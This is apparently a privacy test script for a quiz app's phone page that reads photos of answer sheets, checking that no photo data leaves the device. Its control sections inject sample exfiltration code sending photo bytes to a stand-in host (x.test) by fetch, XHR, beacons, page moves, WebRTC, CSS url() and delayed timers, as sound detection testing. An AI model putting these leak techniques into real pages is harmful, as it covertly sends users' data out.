var pageJs = watchCatches(inline[inline.length - 1].replace(/^<script>/, '').replace(/<\/script>$/, ''), 'mark.html');

function settle() { return new Promise(function (res) { var n = 0; (function spin() { if (++n > 40) return res(); Promise.resolve().then(spin); })(); }); }
async function settled() {
  for (var i = 0; i < 6; i++) await settle();
  // then let the clock run: up to 10 virtual seconds and 40 timers, the promises settling after each one
  var end = CLOCK + 10000, n = 0;
  while (n++ < 40 && runTimers(end - CLOCK, 1)) await settle();
  CLOCK = Math.max(CLOCK, end);
  for (var j = 0; j < 3; j++) await settle();
}

(async function () {
  (0, eval)(pageJs);
  await settled();
  var M = window.VPMark;
  show('the page script ran: it asked to join with the one-use code', !!M && NET.length === 1 && /\/paper\/phone$/.test(NET[0].url), NET.map(function (n) { return n.url; }).join(', '));
  document.getElementById('joinGo').click();
  await settled();
  show('joined: the phone asked which round is waiting', NET.some(function (n) { return /\/host\/paper\/now$/.test(n.url); }));

  // the live camera's way in: the camera loop hands readImage the full frame
  M.readImage({ w: PHOTO.w, h: PHOTO.h, data: PHOTO.data });
  await settled();
  show('the drawn photo was read on the phone (the reader decided the sheet)', M.read && M.read.ok === true, M.read && (M.read.reason || ''));
  show('a sheet the night does not know: the phone asks for a team name', document.getElementById('msgH').textContent === 'New sheet 07');
  document.getElementById('newName').value = 'Nan\'s Army';
  var add = document.getElementById('msgBtns').children.filter(function (b) { return b.textContent === 'Add'; })[0];
  if (add) add.click();
  await settled();
  show('the typed team name went to /host/paper/team, then the sheet was checked', NET.some(function (n) { return /\/host\/paper\/team$/.test(n.url); }) && markCalls >= 2);
  document.getElementById('readNext').click();
  await settled();
  show('the host confirmed: the marks were saved (commit)', NET.some(function (n) { return /\/host\/paper\/mark$/.test(n.url) && JSON.parse(n.body).commit === true; }));

  // "Take a photo instead": a picked file, through the page's own file input handler
  var before = NET.length, file = { name: FILE_NAME, type: 'image/jpeg', size: PHOTO.data.length, __px: { w: PHOTO.w, h: PHOTO.h, data: PHOTO.data } };
  var input = document.getElementById('file');
  input.files = [file];
  input.fire('change', { target: input });
  await settled();
  show('a picked photo is drawn and read on the phone, then only its marks are checked with the Worker', M.from === 'file' && M.read && M.read.ok === true &&
    NET.slice(before).some(function (n) { return /\/host\/paper\/mark$/.test(n.url); }), 'from ' + M.from);
  show('the picked file\'s object URL was let go once drawn', URLS.made.length === 1 && URLS.freed.indexOf(URLS.made[0].url) >= 0);

  print('\nwhat left the phone');
  var ALLOW = {
    '/paper/phone': ['session_id', 'h'],
    '/host/paper/now': ['session_id'],
    '/host/paper/team': ['session_id', 'code', 'round', 'name', 'team'],
    '/host/paper/mark': ['game_id', 'round', 'picks', 'commit', 'code', 'no']
  };
  var probs = [];
  NET.forEach(function (n) {
    var path = n.url.replace(/^https:\/\/game\.venueplay\.com\.au/, '');
    if (!ALLOW[path]) { probs.push('an address not on the list: ' + n.url); return; }
    if (n.method !== 'POST') probs.push(path + ': ' + n.method);
    if (n.bodyType !== 'string') { probs.push(path + ': a body that is not text (' + n.bodyType + ')'); return; }
    if ((n.headers['Content-Type'] || '') !== 'application/json') probs.push(path + ': not sent as JSON');
    var b; try { b = JSON.parse(n.body); } catch (e) { probs.push(path + ': not JSON'); return; }
    Object.keys(b).forEach(function (k) { if (ALLOW[path].indexOf(k) < 0) probs.push(path + ': a key not on the list: ' + k); });
    if (n.body.length > 2000) probs.push(path + ': ' + n.body.length + ' characters (a sheet\'s marks are a few hundred)');
    if (/data:/i.test(n.body)) probs.push(path + ': a data: URL');
    if (/base64|[A-Za-z0-9+\/]{120,}/.test(n.body)) probs.push(path + ': base64');
    if (/(\d{1,3},){64,}/.test(n.body)) probs.push(path + ': a run of pixel numbers');
    if (n.body.indexOf(FILE_NAME) >= 0) probs.push(path + ': the photo\'s file name');
    if (path === '/host/paper/mark') {
      if (!Array.isArray(b.picks) || b.picks.length > 40) probs.push('picks: not a list of at most 40');
      (b.picks || []).forEach(function (p) {
        var ks = Object.keys(p).sort().join();
        if (ks !== 'pick,q') probs.push('a pick with keys ' + ks);
        if (!(p.pick === 'two' || (typeof p.pick === 'number' && p.pick >= -1 && p.pick <= 3))) probs.push('a pick of ' + JSON.stringify(p.pick));
      });
    }
  });
  show('every body sent is JSON with only the allowed keys, small, with no data: URL, base64, pixel run or file name', probs.length === 0, probs.slice(0, 4).join('; '));
  var counts = {}; NET.forEach(function (n) { var p = n.url.replace(/^https:\/\/game\.venueplay\.com\.au/, ''); counts[p] = (counts[p] || 0) + 1; });
  show('and the check is not blind: join, round, team and at least three mark calls were all seen', counts['/paper/phone'] === 1 && counts['/host/paper/now'] >= 1 &&
    counts['/host/paper/team'] === 1 && counts['/host/paper/mark'] >= 3, JSON.stringify(counts));
  show('no XMLHttpRequest, sendBeacon, WebSocket, EventSource, FormData, Blob, FileReader or toDataURL was ever touched', OTHER.length === 0, OTHER.join(', '));
  var keys = Object.keys(STORE), keptOk = keys.length === 1 && /^(local|session):vpMark-/.test(keys[0]);
  var kept = keptOk ? JSON.parse(STORE[keys[0]]) : null;
  show('the phone\'s storage holds the marking pass only (token, expiry, venue, host): no picture, no marks', keptOk && Object.keys(kept).sort().join() === 'exp,host,token,venue' &&
    STORE[keys[0]].length < 300, keys.join(', '));


  print('\nthe other doors out of the page');
  show('no picture by another door: no Image, Audio or element src/href but the picked file\'s blob URL, no HTML (innerHTML, outerHTML) or style with a src, cookie, postMessage, window.open, page move (also a bare location = url), form submit, WebRTC data channel, WebTransport, Worker, share, clipboard, IndexedDB, Cache, service worker or Supabase storage, table, function or channel call',
    OUT.length === 0, OUT.join(', '));
  var leaks = photoIn(VALS);
  show('every value the page handed to anything (calls, storage, address bar, any door) carries none of the photo: not its bytes, as a list, as base64, or in a data: URL; nothing over 2000 characters',
    VALS.length >= 8 && leaks.length === 0, leaks.slice(0, 3).join('; ') + ' (' + VALS.length + ' values)');

  print('\nthe look itself sees what it looks for (controls)');
  var o0 = OUT.length;
  (0, eval)('new Image().src = "https://game.venueplay.com.au/p.gif?d=1"; var sc = document.createElement("script"); sc.src = "https://x.test/a.js?d=1";' +
    'document.cookie = "px=1"; try { parent.postMessage({ px: [1, 2] }, "*"); } catch (e) {} document.getElementById("waitList").innerHTML = "<img src=\'https://x.test/p.gif\'>";' +
    'location.href = "https://x.test/"; window.open("https://x.test/"); document.createElement("canvas").toDataURL("image/jpeg");');
  var seen = OUT.slice(o0).join('|');
  show('the recorders catch an Image beacon, a script src, a cookie, a postMessage, an <img> in HTML, a page move, window.open and a canvas toDataURL',
    seen === 'Image.src|script.src|document.cookie|postMessage|HTML with a src|a page move|window.open' && OTHER[OTHER.length - 1] === 'toDataURL', seen + ' / ' + OTHER.join(','));
  OTHER.pop();
  var o1 = OUT.length;
  (0, eval)('var pc = new RTCPeerConnection({}); pc.createDataChannel("x").send("1"); new Audio("https://x.test/a.mp3?d=1"); var au = new Audio(); au.src = "https://x.test/b.mp3";' +
    'document.getElementById("waitList").outerHTML = "<img src=\'https://x.test/p.gif\'>"; window.location = "https://x.test/"; location = "https://x.test/"; document.location = "https://x.test/";' +
    'new WebTransport("https://x.test/"); location.search = "?d=1"; location.pathname = "/p"; location.hash = "#d"; location.host = "x.test"; location.hostname = "x.test";' +
    'var hb = document.getElementById("waitList"); hb.innerHTML = \'<meta http-equiv="refresh" content="0;URL=https://x.test/p">\'; hb.innerHTML = \'<style>@import "https://x.test/p.css";</style>\';' +
    'hb.innerHTML = \'<table background="https://x.test/p.gif"></table>\'; hb.insertAdjacentHTML("beforeend", \'<video poster="https://x.test/p.gif"></video>\'); hb.insertAdjacentHTML("beforeend", \'<object data="https://x.test/p"></object>\');' +
    'hb.insertAdjacentHTML("beforeend", \'<form action="https://x.test/p"></form>\'); hb.insertAdjacentHTML("beforeend", \'<button formaction="https://x.test/p"></button>\'); hb.insertAdjacentHTML("beforeend", \'<img srcset="https://x.test/p 2x">\');' +
    'hb.insertAdjacentHTML("beforeend", \'<a ping="https://x.test/p">a</a>\'); hb.insertAdjacentHTML("beforeend", \'<svg><use xlink:href="https://x.test/p#a"></use></svg>\'); hb.insertAdjacentHTML("beforeend", \'<meta content="0;url=https://x.test/p">\');');
  var seen2 = OUT.slice(o1).join('|');
  show('the recorders catch a WebRTC data channel (made and sent on), new Audio(url), an Audio src set later, an <img> set by outerHTML, and a bare window.location, location and document.location assignment, WebTransport, a set of location.search, pathname, hash, host and hostname, and HTML (innerHTML, insertAdjacentHTML) with a meta refresh, @import, background, poster, data, action, formaction, srcset, ping, xlink:href or content url=',
    seen2 === 'RTCPeerConnection|RTCPeerConnection.createDataChannel|RTCDataChannel.send|new Audio|Audio.src|HTML with a src|a page move|a page move|a page move|WebTransport|a page move|a page move|a page move|a page move|a page move|' +
      'HTML with a src|HTML with a src|HTML with a src|HTML with a src|HTML with a src|HTML with a src|HTML with a src|HTML with a src|HTML with a src|HTML with a src|HTML with a src', seen2);
  var sample = 'x = new RTCPeerConnection(); c = pc.createDataChannel("a"); new Audio(u); el.outerHTML = h; window.location = u; location = u; document.location = u; location.search = u;';
  var sample2 = 'new WebTransport(u);', hitNames2 = DOORS.filter(function (d) { return d[1].test(sample2); }).map(function (d) { return d[0]; });
  var hitNames = DOORS.filter(function (d) { return d[1].test(sample); }).map(function (d) { return d[0]; });
  show('the file look sees what it looks for: WebRTC, new Audio(, outerHTML, a bare location assignment and a location.search or pathname set are all on its list, WebTransport alone is on it too, and a == compare or a read of location.search is not',
    ['WebRTC or WebTransport', 'new Audio(url)', 'outerHTML', 'a bare location assignment', 'a location part set'].every(function (n) { return hitNames.indexOf(n) >= 0; }) && hitNames2.join() === 'WebRTC or WebTransport' &&
      !/\blocation\s*=[^=]/.test('if (location == u) {}') && DOORS.every(function (d) { return !d[1].test('if (location.search == u) { x = location.pathname; }'); }), hitNames.join(',') + ' / ' + hitNames2.join(','));
  // timers really run: six leaks the page only makes LATER (setTimeout, setInterval, requestAnimationFrame, a promise chain) are seen like any other
  var oD = OUT.length, nD = NET.length, otD = OTHER.length, vD = VALS.length, fD = TFIRED;
  (0, eval)('var dpx = Array.prototype.slice.call(PHOTO.data, 0, 400).join(",");' +
    'setTimeout(function () { fetch("https://x.test/p", { method: "POST", keepalive: true, body: dpx }); }, 500);' +
    'setTimeout(function () { var x = new XMLHttpRequest(); x.open("POST", "https://x.test/p"); x.send(dpx); }, 1500);' +
    'var dn = 0, di = setInterval(function () { if (++dn === 2) { clearInterval(di); window["loc" + "ation"] = "https://x.test/p?d=" + dpx; } }, 700);' +
    'requestAnimationFrame(function () { var im = document.createElement("im" + "g"); im.setAttribute("s" + "rc", "https://x.test/p.gif?d=" + dpx); });' +
    'requestAnimationFrame(function () { setTimeout(function () { var pc = new window["RTCPeer" + "Connection"](); pc.createDataChannel("d").send(dpx); }, 2000); });' +
    'Promise.resolve().then(function () { setTimeout(function () { Promise.resolve().then(function () { new Audio("https://x.test/a.mp3?d=" + dpx); }); }, 3000); });');
  await settled();
  var dOut = OUT.slice(oD).join('|');
  show('timers really run: six leaks made later (a fetch and an XHR in setTimeout, a location move in setInterval, an img by requestAnimationFrame, a WebRTC data channel and an Audio after a timer and a promise) are all seen, with the photo in the values',
    NET.length === nD + 1 && OTHER.length === otD + 2 && /^img src\|a page move\|RTCPeerConnection\|RTCPeerConnection.createDataChannel\|RTCDataChannel.send\|new Audio$/.test(dOut) && TFIRED - fD >= 8 && photoIn(VALS.slice(vD)).length === 40,   // exactly the control's own 40 finds: a page leak in this window adds more (tests5 review SHOULD 1)
    'net ' + (NET.length - nD) + ', other ' + (OTHER.length - otD) + ', ' + dOut + ', fired ' + (TFIRED - fD) + ', photo finds ' + photoIn(VALS.slice(vD)).length + ' (want 40)');
  OTHER.length = otD;

  // review 4 of the tests: queueMicrotask, requestIdleCallback and MessageChannel are in the stand-in, so a leak scheduled through them is run and recorded
  var nM = NET.length, otM = OTHER.length, vM = VALS.length, oM = OUT.length;
  (0, eval)('var mpx = Array.prototype.slice.call(PHOTO.data, 0, 400).join(",");' +
    'queueMicrotask(function () { fetch("https://x.test/p", { method: "POST", keepalive: true, body: mpx }); });' +
    'requestIdleCallback(function () { var x = new XMLHttpRequest(); x.open("POST", "https://x.test/p"); x.send(mpx); });' +
    'var mc = new MessageChannel(); mc.port1.onmessage = function () { window["loc" + "ation"] = "https://x.test/p?d=" + mpx; }; mc.port2.postMessage(1);' +
    'var mc2 = new MessageChannel(); mc2.port2.addEventListener("message", function () { new window["Au" + "dio"]("https://x.test/a.mp3?d=" + mpx); }); mc2.port1.postMessage(1);');
  await settled();
  show('queueMicrotask, requestIdleCallback and MessageChannel (onmessage and addEventListener) run: a fetch, an XHR, a location move and an Audio made through them are all seen, with the photo in the values',
    NET.length === nM + 1 && OTHER.length === otM + 2 && OUT.slice(oM).join('|') === 'a page move|new Audio' && photoIn(VALS.slice(vM)).length === 24,   // exactly the control's own 24 finds
    'net ' + (NET.length - nM) + ', other ' + (OTHER.length - otM) + ', ' + OUT.slice(oM).join('|') + ', photo finds ' + photoIn(VALS.slice(vM)).length + ' (want 24)');
  OTHER.length = otM;

  // a style element's text, its sheet and style.setProperty carrying url() with the photo are doors; location parts the stand-in has no accessor for are a page move when set
  var oS = OUT.length, vS = VALS.length;
  (0, eval)('var spx = Array.prototype.slice.call(PHOTO.data, 0, 400).join(","), cssu = "{background:url(https://x.test/p?d=" + spx + ")}";' +
    'var st = document.createElement("style"); st.textContent = "@font-face" + cssu; document.head.appendChild(st);' +
    'var s2 = document.createElement("style"); s2["inner" + "Text"] = "a" + cssu;' +
    'var s3 = document.createElement("style"); s3.appendChild(document.createTextNode("a" + cssu));' +
    'var s4 = document.createElement("style"); s4.sheet.insertRule("a" + cssu, 0);' +
    'document.createElement("div").style.setProperty("background", "url(https://x.test/p?d=1)");' +
    'var s6 = document.createElement("script"); s6.textContent = "var a = [" + spx + "]";');
  show('the recorders catch a style element\'s textContent, innerText or appended text, a rule inserted into its sheet and style.setProperty with url() (the photo in the values), and a script element\'s text is searched for the photo',
    OUT.slice(oS).join('|') === 'HTML with a src|HTML with a src|HTML with a src|a style rule with url()|a style url()' && photoIn(VALS.slice(vS)).length >= 5, OUT.slice(oS).join('|'));
  var oL = OUT.length;
  (0, eval)('location.port = "8080"; location.protocol = "http:"; location["ori" + "gin"] = "https://x.test"; location["user" + "name"] = "u"; location["not" + "aPart"] = 1;');
  show('a set of location.port, protocol, origin, username or any other part the stand-in does not list is a page move, and a read of location.port or protocol still works',
    OUT.slice(oL).join('|') === 'a page move|a page move|a page move|a page move|a page move' && location.port === '' && location.protocol === 'https:', OUT.slice(oL).join('|'));

  // review 4 of the tests: the end of the run. Let the clock run on 10 more windows: nothing may still be waiting, and nothing may go out in them
  async function endDrain() {
    var o = OUT.length, n = NET.length, t = OTHER.length, v = VALS.length, f = TFIRED;
    for (var i = 0; i < 10; i++) await settled();
    return { out: OUT.length - o, net: NET.length - n, other: OTHER.length - t, leaks: photoIn(VALS.slice(v)).length, waiting: TIMERS.length, fired: TFIRED - f };
  }
  function endProblems(r) { var p = []; if (r.waiting) p.push(r.waiting + ' timer(s) still waiting'); if (r.out || r.net || r.other) p.push((r.out + r.net + r.other) + ' call(s) went out late'); if (r.leaks) p.push('the photo in a late value (' + r.leaks + ' finds)'); return p; }
  var oE = OUT.length, nE = NET.length, otE = OTHER.length;
  (0, eval)('var epx = Array.prototype.slice.call(PHOTO.data, 0, 400).join(","); setTimeout(function () { fetch("https://x.test/p", { method: "POST", keepalive: true, body: epx }); }, 90000); var ehold = setTimeout(function () {}, 36000000);');
  var rc = endProblems(await endDrain());
  show('the end-of-run look catches a timer that waits for hours (still queued) and a leak that only comes after 90 seconds (sent late, with the photo)',
    rc.join('|') === '1 timer(s) still waiting|1 call(s) went out late|the photo in a late value (8 finds)', rc.join('|'));   // exactly the control's own 8 finds
  timerDel((0, eval)('ehold')); NET.length = nE; OTHER.length = otE; OUT.length = oE;

  var slice = Array.prototype.slice.call(PHOTO.data, FP.at, FP.at + 300);
  var tries = [slice.join(','), JSON.stringify(PHOTO.data).slice(0, 4000), 'data:image/png;base64,' + b64(slice.slice(1)), 'https://x.test/p?d=' + encodeURIComponent(b64(slice.slice(2))),
    'x' + b64(slice) + 'y', 'https://x.test/p.gif?d=' + slice.slice(0, 24).join(','), 'https://x.test/p.gif?d=' + b64(slice.slice(0, 30))];   // the last two are too short for the general rules: only the photo's own bytes find them
  var found = tries.map(function (t) { return photoIn([t]).length > 0; });
  var px = slice.slice(0, 400).join(','), v0 = VALS.length, ha = document.getElementById('waitList');
  ['<meta http-equiv="refresh" content="0;URL=https://x.test/p?d=' + px + '">', '<style>@import "https://x.test/p.css?d=' + px + '";</style>', '<table background="https://x.test/p.gif?d=' + px + '"></table>', '<p>' + px + '</p>'].forEach(function (h) {
    var n = VALS.length; ha.innerHTML = h; found.push(photoIn(VALS.slice(n)).length > 0);
    n = VALS.length; ha.outerHTML = h; found.push(photoIn(VALS.slice(n)).length > 0);
    n = VALS.length; ha.insertAdjacentHTML('beforeend', h); found.push(photoIn(VALS.slice(n)).length > 0);
  });
  location.search = '?d=' + px; location.pathname = '/p/' + px; found.push(photoIn(VALS.slice(v0)).length > 0 && OUT.slice(-2).join() === 'a page move,a page move');
  show('the photo finder finds the drawn photo as a list of bytes, as a JSON object, in a data: URL, as escaped base64 in an address, as bare base64, and as a short list or short base64 in an address that only its own bytes give away, and in HTML written by innerHTML, outerHTML or insertAdjacentHTML (meta refresh, @import, background=, plain text) and in a location.search or pathname set', found.every(Boolean), found.join(','));

  // 28 Nov (tests5 review SHOULD 1 to 5): the new recorders see what they look for
  var oN = OUT.length, vN = VALS.length, sN = SWALLOWED.length, uN = UNKNOWN.length, kN = Object.keys(STORE).length;
  (0, eval)(watchCatches('try { new window["Notifi" + "cation"]("x", { icon: "https://x.test/i" }); } catch (e) {}' +
    'try { window["C" + "SS"].paintWorklet.addModule("https://x.test/w.js"); } catch (e) {}' +
    'try { document["query" + "Selector"]("canvas").toDataURL(); } catch (e) {}' +
    'Promise.reject(new TypeError("x")).then(null, function () {});', 'a control'));
  (0, eval)('window["local" + "Storage"].kp = "1"; window["session" + "Storage"]["kq"] = "2"; setTimeout("1", 10);' +
    'document.createElement("div").style.backgroundImage = "image-set(\\"https://x.test/p\\" 1x)"; document.createElement("div").style.setProperty("background", "-webkit-image-set(url(a) 1x)");' +
    'document.getElementById("waitList").innerHTML = "<div style=\'background:image-set(&quot;https://x.test/p&quot; 1x)\'></div>"; document.createElement("style").sheet.insertRule("a{background:image-set(\\"https://x.test/p\\" 1x)}");');
  await settle();
  var sw = SWALLOWED.slice(sN), uk = UNKNOWN.slice(uN), stk = Object.keys(STORE).slice(kN), cO = OUT.slice(oN).join('|');
  show('the new recorders work: a page try/catch or promise handler that swallows a missing browser part (Notification, CSS.paintWorklet, querySelector, a rejected promise) is seen, a name read off window that the stand-in lacks is seen, a storage write by property is stored, and a timer given text, style image-set() and a sheet rule with image-set() are doors',
    sw.length === 4 && uk.join() === 'Notification,CSS' && stk.join() === 'local:kp,session:kq' && cO === 'a timer given text to run|a style url()|a style url()|HTML with a src|a style rule with url()',
    sw.length + ' swallowed, unknown ' + uk.join() + ', stored ' + stk.join() + ', ' + cO);
  SWALLOWED.length = sN; UNKNOWN.length = uN; stk.forEach(function (k) { delete STORE[k]; }); OUT.length = oN;

  var re = endProblems(await endDrain());
  show('at the end of the run nothing is still waiting: no timer queued, and 10 more windows of the clock send nothing out (a leak at 60 seconds or an hour is no longer green)', re.length === 0, re.join('; '));

  print('\nat the very end (28 Nov, tests5 review SHOULD 1 and 3)');
  var unw = WATCHED.filter(function (w) { return w.watched !== w.all; });
  show('every catch in mark.html, vp-sheetread.js and vp-papersheet.js is watched (none in a form the watch cannot read)', WATCHED.filter(function (w) { return w.where !== 'a control'; }).length === 3 && unw.length === 0, JSON.stringify(WATCHED));
  show('no error was swallowed anywhere in the run: no page try/catch, timer, queued microtask or promise failure handler hid a ReferenceError or TypeError (a browser part the stand-in lacks, and what it would have sent)',
    SWALLOWED.length === 0, SWALLOWED.slice(0, 3).join('; '));
  show('the page read nothing off window that the stand-in browser does not have (in a real browser it is there, and could send the picture)', UNKNOWN.length === 0, UNKNOWN.slice(0, 8).join(', '));
  var keys2 = Object.keys(STORE), kept2 = keys2.length === 1 && /^(local|session):vpMark-/.test(keys2[0]) ? JSON.parse(STORE[keys2[0]]) : null;
  show('the phone\'s storage at the very end still holds the marking pass only, and nothing written late carries the photo', !!kept2 && Object.keys(kept2).sort().join() === 'exp,host,token,venue' &&
    STORE[keys2[0]].length < 300 && photoIn(keys2.map(function (k) { return STORE[k]; })).length === 0, keys2.join(', '));

  if (bad) { print('\n' + bad + ' FAILED of ' + ran); throw new Error('paper photo no upload: ' + bad + ' failed'); }
  FINISHED = true;
  print('\nALL ' + ran + ' CHECKS PASSED');
})().catch(function (e) { print('ERROR ' + (e && e.stack || e)); bad++; throw e; });
/* jsc exits 0 on a rejected promise, so: run every microtask now (the stand-in has no real timers), then throw here, at the
   top level, when anything failed or the run never got to its end. jsc then exits 3. */
if (typeof drainMicrotasks === 'function') drainMicrotasks();
if (bad || !FINISHED) throw new Error('paper photo no upload: FAILED (' + bad + ' failed' + (FINISHED ? '' : ', the run never finished') + ')');
